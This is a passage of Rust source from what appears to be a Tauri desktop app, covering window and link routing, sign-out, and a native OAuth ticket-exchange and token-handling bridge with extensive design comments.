const APP_LINK_SCHEMES: &[&str] = &["mailto", "openframe-chat"];

/// Whether a link is for one of the [`APP_LINK_SCHEMES`] apps.
fn is_app_link(url: &url::Url) -> bool {
    APP_LINK_SCHEMES.contains(&url.scheme())
}

/// Routes `window.open` / `target="_blank"` requests, which a webview otherwise drops:
/// bundle pages open in a new in-app window, external http(s) links open in the
/// system browser, links to other apps ([`APP_LINK_SCHEMES`]) go to the OS, other
/// schemes are blocked.
///
/// "In-app" means the target origin matches a live window that already hosts
/// bundle content (main/child) — i.e. the app origin Tauri serves the bundle
/// from (`tauri://localhost`; `http://tauri.localhost` on Windows). Matching
/// against a live window instead of hardcoding the origin keeps this correct
/// across platforms and dev/release. Tenant-origin links now open in the
/// browser, since app content no longer lives on the tenant origin.
fn handle_new_window(
    app: &AppHandle,
    url: url::Url,
    features: NewWindowFeatures,
) -> NewWindowResponse<tauri::Wry> {
    if is_app_link(&url) {
        if let Err(e) = open_external(url.as_str()) {
            log::error!("[links] failed to open {} link: {e}", url.scheme());
        }
        return NewWindowResponse::Deny;
    }
    if !matches!(url.scheme(), "http" | "https" | "tauri") {
        log::warn!("blocked new window for scheme '{}': {url}", url.scheme());
        return NewWindowResponse::Deny;
    }

    // NOT Url::origin(): tauri:// is a non-special scheme, so origin() is
    // opaque — and opaque origins are unique per parse, never equal. Compare
    // the (scheme, host, port) triple instead, which also covers Windows'
    // http://tauri.localhost.
    let same_origin = |a: &url::Url, b: &url::Url| {
        a.scheme() == b.scheme() && a.host_str() == b.host_str() && a.port() == b.port()
    };
    let in_app = app.webview_windows().values().any(|w| {
        (w.label() == MAIN_LABEL || w.label().starts_with("child-"))
            && w.url().map(|u| same_origin(&u, &url)).unwrap_or(false)
    });

    if in_app {
        let n = WINDOW_COUNTER.fetch_add(1, Ordering::Relaxed);
        // Cascade so each window is offset instead of stacking exactly on top of
        // the previous one (which made multiple windows look like one). Wraps after 6.
        let offset = (n % 6) as f64 * 36.0;
        // Attach the same handler to the child so links opened from it also work.
        let child_app = app.clone();
        match WebviewWindowBuilder::new(
            app,
            format!("child-{n}"),
            WebviewUrl::External(url.clone()),
        )
        .initialization_script(env_init_script(app))
        .title(WINDOW_TITLE)
        .on_document_title_changed(mirror_document_title)
        .inner_size(1100.0, 800.0)
        .min_inner_size(MIN_WINDOW_WIDTH, MIN_WINDOW_HEIGHT)
        .resizable(true)
        .position(140.0 + offset, 120.0 + offset)
        .background_color(WINDOW_BG)
        .visible(false)
        .on_new_window(move |u, f| handle_new_window(&child_app, u, f))
        .on_page_load(handle_page_load)
        .disable_drag_drop_handler()
        .window_features(features)
        .build()
        {
            Ok(window) => {
                spawn_show_fallback(&window);
                return NewWindowResponse::Create { window };
            }
            Err(e) => {
                log::error!("failed to create child window: {e}");
                return NewWindowResponse::Deny;
            }
        }
    }

    if !matches!(url.scheme(), "http" | "https") {
        log::warn!("blocked new window for non-app url: {url}");
        return NewWindowResponse::Deny;
    }
    if let Err(e) = open_external(url.as_str()) {
        // The host alone: a sign-in address carries its request in the query.
        log::error!(
            "[links] failed to open external url at {}: {e}",
            url.host_str().unwrap_or_default()
        );
    }
    NewWindowResponse::Deny
}

/// Open a URL in the user's default browser without going through a shell
/// (each arg is passed literally, so URL contents can't be interpreted as flags/commands).
///
/// The launcher is reaped on a thread of its own. On Unix it exits as soon as it
/// has handed the URL over, but `Child` does not reap on drop and this process
/// lives in the tray for days — so without this every link opened and every
/// sign-in would leave a zombie behind for the rest of the session. The exit
/// status is worth a line because sign-in hangs on it: a launcher that starts
/// and then fails to hand the URL over otherwise looks exactly like a gateway
/// that never redirected, five minutes later.
fn open_external(url: &str) -> std::io::Result<()> {
    #[cfg(target_os = "macos")]
    let mut cmd = std::process::Command::new("open");
    #[cfg(target_os = "windows")]
    let mut cmd = {
        let mut c = std::process::Command::new("rundll32");
        c.arg("url.dll,FileProtocolHandler");
        c
    };
    #[cfg(target_os = "linux")]
    let mut cmd = std::process::Command::new("xdg-open");

    let mut child = cmd.arg(url).spawn()?;
    std::thread::spawn(move || match child.wait() {
        Ok(status) if !status.success() => log::warn!("url launcher exited with {status}"),
        Err(e) => log::warn!("url launcher could not be waited on: {e}"),
        Ok(_) => {}
    });
    Ok(())
}

/// Raise the main window. Deliberately a no-op when there is none — except in a
/// headless session, where setup never builds one and the no-op would otherwise
/// last the whole process. On Windows a click delivered during setup would
/// otherwise build the window itself, and setup's own `open_main_window` would
/// then find it and reveal it unpainted.
/// Leaving the payload stashed keeps the reveal with `handle_page_load`.
/// Callers acting on a direct user request want [`raise_or_open_main_window`].
pub(crate) fn show_primary_window(app: &AppHandle) {
    let Some(win) = app.get_webview_window(MAIN_LABEL) else {
        // The refusal above rests on setup building a window at all. A headless
        // session never does — so there it protects nothing and would instead
        // make every notification click do nothing for the life of the process.
        // Keyed on the decision setup actually reached, not on the login flag:
        // a login start that an update asked to show a window *does* build one,
        // and racing it is the hazard.
        if autostart::is_headless() {
            raise_or_open_main_window(app);
        }
        return;
    };
    {
        #[cfg(target_os = "macos")]
        let _ = app.set_activation_policy(ActivationPolicy::Regular);
        let _ = win.show();
        let _ = win.unminimize();
        let _ = win.set_focus();
        // After the reveal is requested, not after it lands: off the main
        // thread these are queued messages, so the resume can reach the page a
        // frame before the window does. Harmless — the page's work is a
        // refetch, not a paint.
        set_main_presence(app, true);
        // The window may have sat in the tray for hours. Get the session current
        // before the page's first request 401s into the refresh-or-logout path.
        tokens::refresh_soon(app, "window shown");
    }
}

/// The user asked for the app — from the tray, a relaunch, or a notification
/// button that turned out to need a window. Unlike [`show_primary_window`] this
/// builds one when the process has none, which a `-ToastActivated` launch does:
/// it opens no window in setup, so without this the tray would be inert for the
/// life of that process.
pub(crate) fn raise_or_open_main_window(app: &AppHandle) {
    if let Err(e) = open_main_window(app) {
        log::error!("open main window: {e}");
    }
}

/// Tray "Sign Out": drop the session and the learned tenant, then recreate the
/// main window so the bundle boots to its sign-in screen, which rediscovers the
/// tenant from the user's email against the shared host. destroy(), not close():
/// close() emits CloseRequested, which the tray handler turns into a hide.
fn sign_out(app: &AppHandle) -> Result<(), String> {
    let mut cfg = load_config(app);
    cfg.learned_host = None;
    save_config(app, &cfg)?;
    native_auth_clear_tokens(app.clone())?;
    match app.get_webview_window(MAIN_LABEL) {
        Some(main) => {
            let _ = main.destroy();
            reopen_main_window(app);
        }
        None => open_main_window(app)?,
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// NativeAuth bridge — backs window.__OPENFRAME_SHELL__.nativeAuth (see
// env_init_script). Default browser -> gateway -> the frontend's hand-off page
// (/auth/desktop-return/) -> openframe-console://auth?<outcome> capture ->
// native token exchange -> local token store. Mirrors
// openframe-mobile's NativeAuthPlugin.swift, with the browser in place of
// mobile's ASWebAuthenticationSession.
// ---------------------------------------------------------------------------

#[derive(Default)]
struct AuthState {
    /// The login `native_auth_start` is waiting on. May hold a sender whose
    /// receiver is already gone — a start that timed out leaves its own behind
    /// rather than clearing the slot, because a clear would drop the sender of
    /// whichever login had replaced it and cancel that one instead.
    /// [`finish_login`] handles the dead sender it may find.
    ///
    /// What nothing here can do is tie a callback to the attempt that asked for
    /// it: the callback carries nothing to match on, since the gateway
    /// allow-lists the redirect URI by exact string equality and no nonce of
    /// ours can ride on it (the same gap that leaves the flow without CSRF
    /// protection — see docs/auth-and-notifications.md). So a first browser tab
    /// finished after the user has already started a second attempt resolves
    /// that second attempt with its own result. Since Cancel lets a retry start
    /// within the first ticket's lifetime, that ticket can still be good: the app
    /// then signs in to whichever account the first tab finished with.
    pending_login: Mutex<Option<tokio::sync::oneshot::Sender<Result<CallbackOutcome, String>>>>,
    /// The session a sign-in redeemed, until the page commits it. The page gets the
    /// access half and decides whether to keep the session (`completeShellLogin` in
    /// apps/web resolves the tenant first and may give up); the pair waits here for
    /// `native_auth_set_tokens` to name that access token.
    exchanged: Mutex<Option<NativeAuthTokens>>,
    /// The ticket naming an identity that has no account yet, kept for the signup
    /// screen to read (`native_auth_pending_signup`) and spend
    /// (`native_auth_complete_signup`) through the shell. A newer login drops it.
    signup_ticket: Mutex<Option<String>>,
}

impl AuthState {
    /// The session redeemed for this access token, once.
    fn claim_exchanged(&self, access_token: Option<&str>) -> Option<NativeAuthTokens> {
        let mut exchanged = notifications::lock(&self.exchanged);
        if access_token.is_none() || exchanged.as_ref()?.access_token.as_deref() != access_token {
            return None;
        }
        exchanged.take()
    }

    /// Hold a redeemed session for the page to commit, answering with the bearer
    /// it gets of it.
    fn hold_session(&self, tokens: NativeAuthTokens) -> Result<String, String> {
        let access_token = tokens
            .access_token
            .clone()
            .ok_or("Ticket exchange returned no tokens")?;
        *notifications::lock(&self.exchanged) = Some(tokens);
        Ok(access_token)
    }
}

/// What a login callback carried. Each ticket is a credential: a session ticket
/// is redeemed for tokens by a bare GET, and a signup ticket creates an
/// organization for the identity it names and signs it in. Neither leaves this
/// process, so the page cannot hand one to a script, or to a fetch that reads the
/// refresh token off the answer.
///
/// Only built where the OS hands us the scheme ([`handle_scheme_url`]); elsewhere
/// no login ever completes, so nothing constructs it.
#[cfg_attr(test, derive(Debug, PartialEq))]
#[cfg_attr(
    not(any(target_os = "macos", target_os = "windows", test)),
    allow(dead_code)
)]
enum CallbackOutcome {
    SessionTicket(String),
    SignupTicket(String),
    /// A code in place of a ticket: one the app words itself (`MOBILE_AUTH_ERROR`
    /// in apps/web), or an auth-server reference.
    Error(String),
}

/// A callback's outcome, read in the order the page read it before the shell
/// did: an identity with no account, then a code, then a session ticket.
#[cfg(any(target_os = "macos", target_os = "windows", test))]
fn callback_outcome(url: &url::Url) -> Option<CallbackOutcome> {
    let param = |name: &str| {
        url.query_pairs()
            .find(|(key, _)| key == name)
            .map(|(_, value)| value.into_owned())
            .filter(|value| !value.is_empty())
    };
    param("signupTicket")
        .map(CallbackOutcome::SignupTicket)
        .or_else(|| param("error").map(CallbackOutcome::Error))
        .or_else(|| param("devTicket").map(CallbackOutcome::SessionTicket))
}

/// What `native_auth_start` resolves with: what the page acts on, and no ticket.
/// Read by `completeShellLogin` in apps/web's native-login.ts.
#[derive(Serialize)]
#[serde(
    tag = "outcome",
    rename_all = "camelCase",
    rename_all_fields = "camelCase"
)]
enum LoginOutcome {
    /// Signed in. The pair waits in [`AuthState::exchanged`].
    Session {
        access_token: String,
    },
    /// An identity with no account yet. Its ticket waits in
    /// [`AuthState::signup_ticket`].
    Signup,
    Error {
        code: String,
    },
}

/// Whether a URL the OS handed us is the OAuth callback — our scheme, our
/// `auth` host. Anything else on the scheme (a stray link, a future route) is
/// not a login result and must not resolve one.
///
/// The host is compared case-insensitively because `Url::parse` does not
/// normalise it: for a non-special scheme like ours the host is opaque and kept
/// verbatim, so `//AUTH` would otherwise read as "not a callback" and leave the
/// login to run out its whole timeout.
#[cfg(any(target_os = "macos", target_os = "windows", test))]
fn is_auth_callback(url: &url::Url) -> bool {
    url.scheme() == URI_SCHEME
        && url
            .host_str()
            .is_some_and(|host| host.eq_ignore_ascii_case(AUTH_CALLBACK_HOST))
}

/// Route a URL the OS delivered on our registered scheme. Returns `true` only
/// when it was the OAuth callback **and** a login was waiting for it — an
/// unsolicited or long-stale callback is consumed silently, because acting on
/// one would let any page that can reach the scheme drive this app's window.
///
/// A callback that *cold-starts* the app therefore does nothing: the login it
/// belonged to died with the process that asked for it, and its ticket has a
/// two-minute life. Stashing it for the page about to load would mean completing
/// a sign-in nobody in this process asked for, which is the property this
/// nonce-less callback is least able to justify.
///
/// A callback **without** an outcome fails the login rather than being ignored:
/// the gateway puts one on every `authMobile` callback, so its absence means the
/// flow never reached the BFF callback. The web hand-off page sends exactly that
/// bare callback when the gateway landed it with nothing, so waiting out the full
/// timeout would tell the user nothing.
#[cfg(any(target_os = "macos", target_os = "windows"))]
fn handle_scheme_url(app: &AppHandle, url: &str) -> bool {
    let Ok(parsed) = url::Url::parse(url) else {
        return false;
    };
    if !is_auth_callback(&parsed) {
        return false;
    }
    finish_login(
        app,
        callback_outcome(&parsed).ok_or_else(|| LOGIN_INCOMPLETE_ERROR.into()),
    )
}

/// Resolve the pending native_auth_start(), reporting whether there was one.
/// Only the first resolution wins; a callback arriving with nothing parked — a
/// stale link, or a login that already timed out — is a no-op beyond the log.
#[cfg(any(target_os = "macos", target_os = "windows"))]
fn finish_login(app: &AppHandle, result: Result<CallbackOutcome, String>) -> bool {
    let state: State<'_, AuthState> = app.state();
    let Some(tx) = notifications::lock(&state.pending_login).take() else {
        log::info!("[auth] scheme callback arrived with no login waiting — ignored");
        return false;
    };
    match &result {
        Ok(CallbackOutcome::SessionTicket(_)) => {
            log::info!("[auth] login callback captured: a session ticket")
        }
        Ok(CallbackOutcome::SignupTicket(_)) => {
            log::info!("[auth] login callback captured: a signup ticket")
        }
        // Not the code itself: any page can launch the scheme with any value.
        Ok(CallbackOutcome::Error(_)) => {
            log::info!("[auth] login callback captured: an outcome code")
        }
        Err(e) => log::info!("[auth] login ended without an outcome: {e}"),
    }
    // A send that fails means the waiter gave up between the take above and here
    // — say so rather than let the capture line stand as the last word.
    if tx.send(result).is_err() {
        log::info!("[auth] the login it belonged to had already ended — callback dropped");
        return false;
    }
    true
}

/// NativeAuth.start: run the gateway BFF OAuth flow in the user's **default
/// browser** and resolve with what its callback carried (`?devTicket=`,
/// `?signupTicket=` or `?error=`) as a [`LoginOutcome`]. A session ticket is
/// redeemed here and a signup ticket kept here: the page never holds either.
///
/// The browser is the point. A login window of our own is a fresh cookie jar, so
/// an identity provider the user is already signed into on this machine cannot
/// see that session and asks for credentials again; the default browser holds
/// it. It also keeps us out of the embedded-webview user agents Google rejects
/// with `disallowed_useragent`.
///
/// The price is that nothing about the flow is observable from here any more —
/// no navigation callbacks, no window to close. The gateway redirects to the
/// frontend's hand-off page on the shared host (`/auth/desktop-return/`), which
/// shows the outcome in the tab and launches [`URI_SCHEME`] with it; the result
/// comes back only when the OS hands us that URL ([`handle_scheme_url`]). That
/// is why `callback_scheme` is checked against what we actually registered
/// instead of being taken on faith: the frontend names it as
/// `DESKTOP_APP_SCHEME`, which a web test pins to this constant, so a mismatch
/// would otherwise end in the timeout below — better to fail immediately than to
/// hang for five minutes.
///
/// The old "accept ANY url carrying a ticket" fallback is gone with the window.
/// A gateway that rewrites the redirect to the tenant root now leaves the ticket
/// in the browser where this process cannot reach it, so on the SaaS side this
/// flow *requires* the hand-off page in `openframe.gateway.redirect.allowed-uris`.
#[tauri::command]
async fn native_auth_start(
    app: AppHandle,
    state: State<'_, AuthState>,
    url: String,
    callback_scheme: Option<String>,
) -> Result<LoginOutcome, String> {
    let login_url = url::Url::parse(&url).map_err(|e| format!("Invalid login URL: {e}"))?;
    // This URL is about to be handed to the OS launcher, which will open
    // whatever it names — a `file:` or shell-handled scheme would be an
    // application launch, not a login. Same gate `handle_new_window` puts in
    // front of the same launcher for the same reason.
    if !matches!(login_url.scheme(), "http" | "https") {
        log::error!("[auth] refusing to open a {} login URL", login_url.scheme());
        return Err("Login URL must be http(s)".into());
    }
    let scheme = callback_scheme.as_deref().unwrap_or("<none>");
    if scheme != URI_SCHEME {
        log::error!(
            "[auth] frontend asked to complete on {scheme}://, which this app does not claim \
             — check DESKTOP_APP_SCHEME in apps/web/src/lib/desktop-auth-return.ts"
        );
        return Err(match callback_scheme {
            Some(_) => format!("Login callback scheme {scheme} is not the registered {URI_SCHEME}"),
            None => "Login started without a callback scheme".into(),
        });
    }
    log::info!(
        "[auth] opening login in the default browser at {}",
        login_url.origin().ascii_serialization()
    );

    let (tx, rx) = tokio::sync::oneshot::channel();
    if let Some(stale) = notifications::lock(&state.pending_login).replace(tx) {
        let _ = stale.send(Err(USER_CANCELED_ERROR.into()));
    }
    *notifications::lock(&state.exchanged) = None;
    *notifications::lock(&state.signup_ticket) = None;

    // `spawn`, so nothing here waits on the browser, and no shell, so the URL's
    // own characters can't be read as flags or commands.
    if let Err(e) = open_external(login_url.as_str()) {
        log::error!("[auth] could not open the default browser: {e}");
        return Err(format!("Could not open the browser: {e}"));
    }

    let outcome = match tokio::time::timeout(LOGIN_TIMEOUT, rx).await {
        Ok(Ok(result)) => result?,
        // Sender dropped without sending. A replacement sends USER_CANCELED
        // rather than dropping, so in practice this is process teardown.
        Ok(Err(_)) => return Err(USER_CANCELED_ERROR.into()),
        Err(_) => {
            log::warn!(
                "[auth] no callback on {URI_SCHEME}://{AUTH_CALLBACK_HOST} within {}s — the \
                 browser flow never came back (is the hand-off page \
                 https://<shared host>/auth/desktop-return/# in the gateway's \
                 redirect.allowed-uris?)",
                LOGIN_TIMEOUT.as_secs()
            );
            return Err(LOGIN_TIMEOUT_ERROR.into());
        }
    };
    match outcome {
        CallbackOutcome::SessionTicket(ticket) => {
            let tokens = tokio::time::timeout(TICKET_TIMEOUT, redeem_session_ticket(&app, &ticket))
                .await
                .map_err(|_| {
                    log::warn!("[auth] ticket exchange timed out");
                    "Ticket exchange failed: timed out".to_string()
                })??;
            let access_token = state.hold_session(tokens)?;
            Ok(LoginOutcome::Session { access_token })
        }
        CallbackOutcome::SignupTicket(ticket) => {
            *notifications::lock(&state.signup_ticket) = Some(ticket);
            Ok(LoginOutcome::Signup)
        }
        CallbackOutcome::Error(code) => Ok(LoginOutcome::Error { code }),
    }
}

/// End the parked login as the user's own cancel, reporting whether one was
/// waiting. `USER_CANCELED` is the code the frontend keeps quiet.
fn cancel_pending_login(state: &AuthState) -> bool {
    match notifications::lock(&state.pending_login).take() {
        Some(tx) => tx.send(Err(USER_CANCELED_ERROR.into())).is_ok(),
        None => false,
    }
}

/// NativeAuth.cancel: the app's Cancel while the browser sign-in is open. The
/// browser tab is ours to abandon but not to close, so this is the only end
/// besides the timeout that the user can choose. Nothing waiting is not an
/// error: the browser may have finished in the same instant. It is reported,
/// though, so the app does not confirm a cancel that the callback beat.
#[tauri::command]
fn native_auth_cancel(state: State<'_, AuthState>) -> bool {
    let canceled = cancel_pending_login(&state);
    if canceled {
        log::info!("[auth] login canceled from the app");
    }
    canceled
}

/// A ticket call that has not answered by then has failed: the redemption in
/// `native_auth_start`, which runs after the browser has finished, where the wait
/// screen's Cancel no longer reaches it, and the signup screen's identity lookup.
/// Once an organization is asked for, only the connect is bounded, its sign-in
/// included: creating one is slow by nature, and failing either early would
/// leave the organization made and the user told otherwise.
const TICKET_CONNECT_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(5);
const TICKET_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(15);

/// For the shared-host calls that spend a ticket. No redirects: the ticket was
/// sent to this host, and an answer from anywhere else is no answer. Their errors
/// are reported `without_url`: the URL carries the ticket when the request did,
/// and an error reaches the log, which the page reads too (`log://log`).
fn ticket_client() -> Result<reqwest::Client, String> {
    reqwest::Client::builder()
        .connect_timeout(TICKET_CONNECT_TIMEOUT)
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .map_err(|e| format!("HTTP client: {e}"))
}

/// Redeem a session ticket at the shared host's `/oauth/dev-exchange`: a GET whose
/// `Access-Token` / `Refresh-Token` answer headers are the session.
async fn redeem_session_ticket(app: &AppHandle, ticket: &str) -> Result<NativeAuthTokens, String> {
    let mut url = shared_endpoint(
        shared_host(&load_config(app)).as_deref(),
        "/oauth/dev-exchange",
    )?;
    url.query_pairs_mut().append_pair("ticket", ticket);
    // Log the origin only — the ticket rides in the query string.
    let origin = url.origin().ascii_serialization();
    let response = ticket_client()?
        .get(url)
        .send()
        .await
        .map_err(reqwest::Error::without_url)
        .inspect_err(|e| log::warn!("[auth] ticket exchange at {origin} failed: {e}"))
        .map_err(|e| format!("Ticket exchange failed: {e}"))?;
    let status = response.status();
    if !status.is_success() {
        log::warn!("[auth] ticket exchange at {origin} rejected: HTTP {status} (404 can mean dev-ticket is disabled on that gateway)");
        return Err(format!("Ticket exchange failed: HTTP {status}"));
    }
    let header = |name: &str| {
        response
            .headers()
            .get(name)
            .and_then(|v| v.to_str().ok())
            .map(str::to_string)
    };
    let tokens = NativeAuthTokens {
        access_token: header("Access-Token"),
        refresh_token: header("Refresh-Token"),
    };
    log::info!(
        "[auth] ticket exchange at {origin}: HTTP {status} (access: {}, refresh: {})",
        tokens.access_token.is_some(),
        tokens.refresh_token.is_some()
    );
    Ok(tokens)
}

fn held_signup_ticket(state: &AuthState) -> Result<String, String> {
    notifications::lock(&state.signup_ticket)
        .clone()
        .ok_or_else(|| "No sign-up is waiting".into())
}

/// Who a signup ticket names: the auth server's `/sso/pending` answer, read as
/// `PendingSsoIdentity` in apps/web's auth-api-client.ts.
#[derive(Serialize, Deserialize)]
#[cfg_attr(test, derive(Debug, PartialEq))]
#[serde(rename_all = "camelCase")]
struct PendingSignupIdentity {
    email: String,
    first_name: Option<String>,
    last_name: Option<String>,
    provider: String,
}

/// NativeAuth.pendingSignup: who the held signup ticket names, for the signup
/// screen to show. Any failure reads there as an expired sign-up.
#[tauri::command]
async fn native_auth_pending_signup(
    app: AppHandle,
    state: State<'_, AuthState>,
) -> Result<PendingSignupIdentity, String> {
    let ticket = held_signup_ticket(&state)?;
    let mut url = shared_endpoint(
        shared_host(&load_config(&app)).as_deref(),
        "/sas/oauth/login/sso/pending",
    )?;
    url.query_pairs_mut().append_pair("ticket", &ticket);
    let response = ticket_client()?
        .get(url)
        .header("Accept", "application/json")
        .timeout(TICKET_TIMEOUT)
        .send()
        .await
        .map_err(reqwest::Error::without_url)
        .inspect_err(|e| log::warn!("[auth] sign-up lookup failed: {e}"))
        .map_err(|e| format!("Sign-up lookup failed: {e}"))?;
    let status = response.status();
    if !status.is_success() {
        log::info!("[auth] sign-up lookup answered HTTP {status}");
        return Err(format!("Sign-up lookup failed: HTTP {status}"));
    }
    let body = response
        .text()
        .await
        .map_err(|e| format!("Sign-up lookup failed: {}", e.without_url()))?;
    serde_json::from_str(&body).map_err(|e| format!("Sign-up lookup failed: {e}"))
}

/// NativeAuth.completeSignup: create the organization for the held identity and
/// sign it in. The gateway answers with a session ticket, redeemed here as a
/// login's is, so this ends as a login does: with the bearer, and the pair held
/// for `native_auth_set_tokens`.
///
/// Rejects with the gateway's own sentence when it gave one (a taken domain),
/// which the form shows and the user can correct, the ticket still held for the
/// retry; with nothing otherwise, which the page words itself.
#[tauri::command]
async fn native_auth_complete_signup(
    app: AppHandle,
    state: State<'_, AuthState>,
    tenant_name: String,
    tenant_domain: String,
    attribution: Option<serde_json::Value>,
) -> Result<LoginOutcome, Option<String>> {
    let ticket = held_signup_ticket(&state).map_err(|_| None)?;
    let url = shared_endpoint(
        shared_host(&load_config(&app)).as_deref(),
        "/oauth/login/sso/complete",
    )
    .map_err(|e| {
        log::warn!("[auth] sign-up not completed: {e}");
        None
    })?;
    let mut body = serde_json::json!({
        "ticket": ticket,
        "tenantName": tenant_name,
        "tenantDomain": tenant_domain,
    });
    if let Some(attribution) = attribution {
        body["attribution"] = attribution;
    }
    let client = ticket_client().map_err(|_| None)?;
    let response = client
        .post(url)
        .header("Accept", "application/json")
        .header("Content-Type", "application/json")
        .body(body.to_string())
        .send()
        .await
        .map_err(|e| {
            log::warn!("[auth] sign-up completion failed: {}", e.without_url());
            None
        })?;
    let status = response.status();
    let answer: serde_json::Value = response
        .text()
        .await
        .ok()
        .and_then(|text| serde_json::from_str(&text).ok())
        .unwrap_or_default();
    let field = |key: &str| {
        answer
            .get(key)
            .and_then(serde_json::Value::as_str)
            .filter(|value| !value.is_empty())
            .map(str::to_string)
    };
    if !status.is_success() {
        log::info!("[auth] sign-up completion rejected: HTTP {status}");
        return Err(field("error"));
    }
    let Some(session_ticket) = field("devTicket") else {
        log::warn!("[auth] sign-up completion answered HTTP {status} without a session ticket");
        return Err(None);
    };
    // Only the ticket just spent: a login started meanwhile may hold its own.
    {
        let mut held = notifications::lock(&state.signup_ticket);
        if held.as_deref() == Some(ticket.as_str()) {
            *held = None;
        }
    }
    let tokens = redeem_session_ticket(&app, &session_ticket)
        .await
        .map_err(|_| None)?;
    let access_token = state.hold_session(tokens).map_err(|_| None)?;
    Ok(LoginOutcome::Session { access_token })
}

/// Fresh-on-read: refreshes first when the stored access token is missing or
/// expiring, so the webview resumes instantly after long idle.
#[tauri::command]
async fn native_auth_get_tokens(app: AppHandle) -> Result<PageTokens, String> {
    Ok(tokens::ensure_fresh(&app).await.into())
}

/// NativeAuth.revokeSession: the half of sign-out that needs the refresh token,
/// which the webview no longer has. Reports whether the gateway answered, the
/// contract of the webview's `logoutAsync`.
#[tauri::command]
async fn native_auth_revoke_session(app: AppHandle, tenant_id: Option<String>) -> bool {
    tokens::revoke_session(&app, tenant_id).await
}

/// Shell-owned refresh, delegated to by the webview's token-refresh-manager on
/// upstream 401s. Force-refreshes (exp can't predict revocation), dampened by
/// the access token the webview says the gateway refused.
///
/// `rejected_access_token` is that token, passed through the bridge by
/// `env_init_script`; see [`tokens::damping_token`] for why it, and not the
/// stored token, is what the refresh is dampened against.
///
/// A transient failure rejects, and the webview takes a rejection to mean
/// "transient": `executeRefresh` maps it to the `transient` outcome, which every
/// caller of `refreshTokens` (apiClient, auth-api-client, the Relay environment)
/// answers by failing that one request and leaving the session alone, while
/// `refreshAccessToken` callers read it as "do not retry". Only a resolve with
/// no access token is `terminal` and reaches `forceLogout`, which calls back into
/// `native_auth_clear_tokens` and deletes a refresh token that is good for days —
/// so deciding a session is over stays where custody is: `tokens::refresh` clears
/// the store itself and then resolves empty. The bundle is the one staged from this
/// commit (`scripts/build-web.sh`) and an update replaces shell and bundle
/// together, so no older bundle meets this behaviour. It used to resolve with the
/// stored tokens instead, which the webview reads as `refreshed`: it retried with
/// the same rejected bearer, got another 401, and rotated again.
#[tauri::command]
async fn native_auth_refresh_tokens(
    app: AppHandle,
    rejected_access_token: Option<String>,
) -> Result<PageTokens, String> {
    log::info!("[tokens] webview requested a refresh (upstream 401)");
    let prev_access = tokens::damping_token(
        rejected_access_token,
        tokens::load_tokens(&app).access_token,
    );
    tokens::refresh(&app, true, prev_access, "webview upstream 401")
        .await
        .map(PageTokens::from)
}

/// Commit the session a sign-in of this shell redeemed, named by its access token.
/// It is the only write the page has: the shell redeems every ticket itself, so a
/// page naming anything else (a pair a script found or made up) is refused, not
/// stored.
///
/// Merge semantics and the lock they need both live in `tokens::merge_and_save`:
/// a write from the webview must not land on top of a rotation the shell
/// completed in between.
#[tauri::command]
async fn native_auth_set_tokens(
    app: AppHandle,
    state: State<'_, AuthState>,
    access_token: Option<String>,
) -> Result<(), String> {
    let Some(session) = state.claim_exchanged(access_token.as_deref()) else {
        log::warn!("[tokens] refused a token write that names no sign-in of this shell");
        return Err("No sign-in is waiting for these tokens".into());
    };
    log::info!(
        "[tokens] webview committed its sign-in (refresh: {})",
        session.refresh_token.is_some()
    );
    tokens::merge_and_save(&app, session.access_token, session.refresh_token).await?;
    // A sign-in on a connection that never dropped (the previous user signed
    // out under it) gets no Connected event — subscribe for the new user here.
    nats::resubscribe(&app);
    Ok(())
}

#[tauri::command]
fn native_auth_clear_tokens(app: AppHandle) -> Result<(), String> {
    // Who cleared the session matters in post-mortems: this path is the
    // webview (force-logout / sign-out) or the tray's Sign Out — the shell's
    // own refresh logs its 401-clear separately in tokens.rs.
    log::info!("[tokens] tokens cleared (webview logout or tray sign-out)");
    *notifications::lock(&app.state::<AuthState>().exchanged) = None;
    // Every logout funnels through here, so this is the one place that reliably
    // tears down the signed-out user's notification subscription.
    notifications::end_session(&app);
    tokens::clear_tokens(&app)
}

/// Persist the tenant host the frontend learned from the OAuth callback, so
/// shell-side networking (token refresh, the NATS notification plane) has a
/// gateway without depending on webview localStorage.
#[tauri::command]
fn native_auth_set_tenant_host(app: AppHandle, origin: String) -> Result<(), String> {
    let mut cfg = load_config(&app);
    let normalized = tenant_origin(&origin, shared_host(&cfg).as_deref())
        .inspect_err(|e| log::warn!("[auth] refused a tenant host: {e}"))?;
    if cfg.learned_host.as_deref() != Some(normalized.as_str()) {
        log::info!("learned tenant host: {normalized}");
        cfg.learned_host = Some(normalized);
        save_config(&app, &cfg)?;
        // Login writes tokens before it pushes the host, so this — not
        // native_auth_set_tokens — is where a tenant switch becomes visible.
        // The live connection belongs to the tenant being left.
        nats::reconnect(&app);
        updater::spawn_tenant_check(app.clone());
    }
    Ok(())
}

/// Called once per webview document, when its `notification:click` listener
/// mounts. Opens the click gate and returns a click that happened before the
/// listener existed (a notification click that cold-started the app), if any.
///
/// Child windows run the same bundle and so call this too; only the main window
/// is ever emitted to, so anyone else must not open the gate or drain the stash.
#[tauri::command]
fn take_pending_notification_click(window: WebviewWindow) -> Option<serde_json::Value> {
    if window.label() != MAIN_LABEL {
        return None;
    }
    notifications::take_startup_click(window.app_handle())
}

/// Deliver a scheme URI carried in a process's arguments — how Windows delivers
/// an OAuth callback, a toast click, an "Open the app" and a playbook link, either as our own argv (cold start)
/// or forwarded by the single-instance plugin (warm). macOS delivers neither
/// this way: URL activation there is an Apple Event, which reaches us as
/// `RunEvent::Opened`.
///
/// Notification delivery raises the window only when there already is one, so
/// callers still have to decide whether this process should have one at all —
/// which is why this reports whether it delivered anything.
#[cfg(target_os = "windows")]
fn handle_scheme_argv(app: &AppHandle, args: &[String]) -> bool {
    args.iter().any(|arg| {
        handle_scheme_url(app, arg)
            || download_link::handle_url(app, arg)
            || playbook_link::handle_url(app, arg)
            || notifications::handle_notification_uri(app, arg)
    })
}

/// Register [`URI_SCHEME`] for this executable (HKCU, no elevation). Re-written
/// on every launch so the command always points at the current exe path.
///
/// Windows has no equivalent of the macOS bundle's `CFBundleURLTypes`, so the
/// one scheme both uses ride on — the OAuth callback and toast clicks — is
/// written here.
#[cfg(target_os = "windows")]
fn register_url_scheme() {
    let Ok(exe) = std::env::current_exe() else {
        log::warn!("[scheme] current_exe unavailable — sign-in and toast clicks will not work");
